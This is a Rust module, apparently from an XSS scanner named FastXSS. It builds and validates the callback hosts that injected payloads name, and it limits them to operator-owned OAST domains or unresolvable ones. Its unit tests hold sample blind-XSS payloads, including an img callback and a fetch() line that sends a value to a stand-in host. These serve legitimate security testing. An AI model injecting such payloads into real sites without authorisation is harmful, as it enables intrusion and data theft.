//! The hosts that payloads name.
//!
//! A payload never names a real third-party domain. A stored payload can stay
//! in the target's data long after the scan and load in a real visitor's
//! browser, so any host it names must be one the operator controls, or one
//! that can't resolve at all.
//!
//! - Payloads that load an external resource use the `{{OAST}}` placeholder.
//!   It becomes the operator's own callback (OAST) domain, given with
//!   `--oast-domain`, or [`DEFAULT_PAYLOAD_HOST`] without one. Payload files
//!   put the canary in front of it (`{{CANARY}}.{{OAST}}`), so a callback can
//!   be matched to the injection that caused it.
//! - Payloads that are only checked for reflection name
//!   [`DEFAULT_PAYLOAD_HOST`] directly.
//!
//! `.invalid` is reserved (RFC 2606, RFC 6761): it never resolves, so a
//! browser that renders such a payload makes no request.
//!
//! Blind-XSS payloads call back to [`BlindCallback`]: the run's OAST server
//! when `--oast-domain` is given (`//<canary>.<oast-domain>`, the same scheme
//! as above), otherwise FastXSS's own listener on 127.0.0.1.

use crate::payloads::canary::{CANARY_RANDOM_LEN, DEFAULT_CANARY_PREFIX};

/// Placeholder in payload files for the payload host.
pub const OAST_PLACEHOLDER: &str = "{{OAST}}";

/// Placeholder in blind payload files for the callback base URL. Blind
/// payloads write `{{CALLBACK}}/c/{{CANARY}}`.
pub const CALLBACK_PLACEHOLDER: &str = "{{CALLBACK}}";

/// The payload host when no `--oast-domain` is given.
pub const DEFAULT_PAYLOAD_HOST: &str = "fastxss.invalid";

/// Longest domain name DNS allows, in its text form without a trailing dot.
const MAX_DNS_NAME_LEN: usize = 253;

/// Longest accepted `--oast-domain`: room for a canary label with the default
/// prefix in front of it (`fxss` + 8 characters + `.`) within DNS's limit. A
/// longer `--canary-prefix` leaves less room; [`check_canary_fits`] checks
/// the combination at startup.
const MAX_OAST_DOMAIN_LEN: usize =
    MAX_DNS_NAME_LEN - (DEFAULT_CANARY_PREFIX.len() + CANARY_RANDOM_LEN + 1);

/// Checks that `<canary>.<oast-domain>` fits DNS's length limit with this
/// canary prefix. Called at startup, before anything is sent.
pub fn check_canary_fits(canary_prefix: &str, oast_domain: &str) -> Result<(), String> {
    let len = canary_prefix.len() + CANARY_RANDOM_LEN + 1 + oast_domain.len();
    if len > MAX_DNS_NAME_LEN {
        return Err(format!(
            "--oast-domain is too long for this --canary-prefix: <canary>.<domain> \
             would be {len} characters, and a domain name can have at most \
             {MAX_DNS_NAME_LEN}"
        ));
    }
    Ok(())
}

/// Where blind-XSS payloads call back to.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BlindCallback {
    /// FastXSS's own listener: `http://<host>:<port>/c/<canary>`.
    Listener { host: String, port: u16 },
    /// The run's OAST server: `//<canary>.<domain>`. The orchestrator polls
    /// it and matches each callback to the injection by the canary.
    Oast { domain: String },
}

impl BlindCallback {
    /// The host a payload with this canary calls.
    pub fn host(&self, canary: &str) -> String {
        match self {
            BlindCallback::Listener { host, .. } => host.clone(),
            BlindCallback::Oast { domain } => format!("{canary}.{domain}"),
        }
    }

    /// Fills a blind payload template's callback: `{{CALLBACK}}/c/{{CANARY}}`
    /// becomes the canary's callback URL, and any other `{{CALLBACK}}` its
    /// base. `{{CANARY}}` and `{{OAST}}` are left for `PayloadEngine::fill`.
    pub fn fill(&self, template: &str, canary: &str) -> String {
        let (url, base) = match self {
            BlindCallback::Listener { host, port } => {
                let base = format!("http://{host}:{port}");
                (format!("{base}/c/{canary}"), base)
            }
            // Scheme-relative, like the other external-resource payloads, so
            // the callback uses the page's own scheme.
            BlindCallback::Oast { domain } => {
                let url = format!("//{canary}.{domain}");
                (url.clone(), url)
            }
        };
        template
            .replace(&format!("{CALLBACK_PLACEHOLDER}/c/{{{{CANARY}}}}"), &url)
            .replace(CALLBACK_PLACEHOLDER, &base)
    }
}

/// clap value parser for `--oast-domain`: a DNS name only, without a scheme,
/// port or path. Returned lower-case, without a trailing dot.
pub fn parse_oast_domain(raw: &str) -> Result<String, String> {
    let domain = raw.trim().trim_end_matches('.').to_ascii_lowercase();
    if domain.is_empty() {
        return Err("the domain is empty".into());
    }
    if domain.contains("://") || domain.contains(['/', ':', '@', '?', '#']) {
        return Err("give a domain name only, without a scheme, port or path".into());
    }
    if domain.len() > MAX_OAST_DOMAIN_LEN {
        return Err(format!(
            "the domain is longer than {MAX_OAST_DOMAIN_LEN} characters"
        ));
    }
    for label in domain.split('.') {
        let valid = !label.is_empty()
            && label.len() <= 63
            && !label.starts_with('-')
            && !label.ends_with('-')
            && label
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'-');
        if !valid {
            return Err(format!("'{label}' is not a valid DNS label"));
        }
    }
    let last = domain.rsplit('.').next().unwrap_or_default();
    if last.bytes().all(|b| b.is_ascii_digit()) {
        return Err("give a domain name, not an IP address".into());
    }
    Ok(domain)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_and_normalises_a_domain() {
        assert_eq!(
            parse_oast_domain("oast.example.com").unwrap(),
            "oast.example.com"
        );
        assert_eq!(
            parse_oast_domain(" OAST.Example.COM. ").unwrap(),
            "oast.example.com"
        );
        assert_eq!(
            parse_oast_domain("abc123-run.oast.example.net").unwrap(),
            "abc123-run.oast.example.net"
        );
    }

    #[test]
    fn rejects_urls_ports_and_paths() {
        for bad in [
            "https://oast.example.com",
            "oast.example.com:8080",
            "oast.example.com/path",
            "user@oast.example.com",
        ] {
            assert!(parse_oast_domain(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn rejects_ip_addresses_and_bad_labels() {
        for bad in [
            "",
            ".",
            "192.0.2.10",
            "-bad.example.com",
            "bad-.example.com",
            "a..example.com",
            "under_score.example.com",
            "spa ce.example.com",
            "[2001:db8::1]",
        ] {
            assert!(parse_oast_domain(bad).is_err(), "{bad:?}");
        }
        let long_label = format!("{}.example.com", "a".repeat(64));
        assert!(parse_oast_domain(&long_label).is_err());
    }

    #[test]
    fn leaves_room_for_the_canary_label() {
        let label = "a".repeat(60);
        let too_long = [label.as_str(); 4].join("."); // 243 characters
        assert!(parse_oast_domain(&too_long).is_err());
        let fits = [label.as_str(); 3].join(".") + ".example.com"; // 194
        assert!(parse_oast_domain(&fits).is_ok());
    }

    /// A domain of `len` characters made of valid labels.
    fn domain_of_len(len: usize) -> String {
        // 50-character labels: every 51st character is a dot, never the last.
        let domain: String = (0..len)
            .map(|i| if (i + 1) % 51 == 0 && i + 1 < len { '.' } else { 'a' })
            .collect();
        assert_eq!(domain.len(), len);
        assert!(parse_oast_domain(&domain).is_ok() || len > MAX_OAST_DOMAIN_LEN);
        domain
    }

    #[test]
    fn the_default_prefix_fits_every_accepted_domain() {
        assert_eq!(MAX_OAST_DOMAIN_LEN, 240);
        let longest = domain_of_len(MAX_OAST_DOMAIN_LEN);
        assert!(parse_oast_domain(&longest).is_ok());
        assert!(check_canary_fits(DEFAULT_CANARY_PREFIX, &longest).is_ok());
    }

    #[test]
    fn a_longer_prefix_needs_a_shorter_domain() {
        // A run token: 9 characters, so 9 + 8 + 1 = 18 leaves 235.
        let prefix = "i7b7da811";
        assert!(check_canary_fits(prefix, &domain_of_len(235)).is_ok());
        let err = check_canary_fits(prefix, &domain_of_len(236)).unwrap_err();
        assert!(err.contains("254 characters"), "{err}");
        // The longest prefix, 16: 16 + 8 + 1 = 25 leaves 228.
        let prefix = "a".repeat(16);
        assert!(check_canary_fits(&prefix, &domain_of_len(228)).is_ok());
        assert!(check_canary_fits(&prefix, &domain_of_len(229)).is_err());
    }

    #[test]
    fn oast_callbacks_name_the_canary_under_the_oast_domain() {
        let cb = BlindCallback::Oast {
            domain: "oast.example.com".into(),
        };
        assert_eq!(cb.host("fxssabcd1234"), "fxssabcd1234.oast.example.com");
        assert_eq!(
            cb.fill("<img src=\"{{CALLBACK}}/c/{{CANARY}}\">", "fxssabcd1234"),
            "<img src=\"//fxssabcd1234.oast.example.com\">"
        );
        assert_eq!(
            cb.fill("fetch('{{CALLBACK}}/c/{{CANARY}}?c='+x)", "fxssabcd1234"),
            "fetch('//fxssabcd1234.oast.example.com?c='+x)"
        );
        assert_eq!(
            cb.fill("<a href={{CALLBACK}}>", "fxssabcd1234"),
            "<a href=//fxssabcd1234.oast.example.com>"
        );
    }

    #[test]
    fn listener_callbacks_keep_their_path() {
        let cb = BlindCallback::Listener {
            host: "127.0.0.1".into(),
            port: 8844,
        };
        assert_eq!(cb.host("fxssabcd1234"), "127.0.0.1");
        assert_eq!(
            cb.fill("<img src=\"{{CALLBACK}}/c/{{CANARY}}\">", "fxssabcd1234"),
            "<img src=\"http://127.0.0.1:8844/c/fxssabcd1234\">"
        );
    }
}
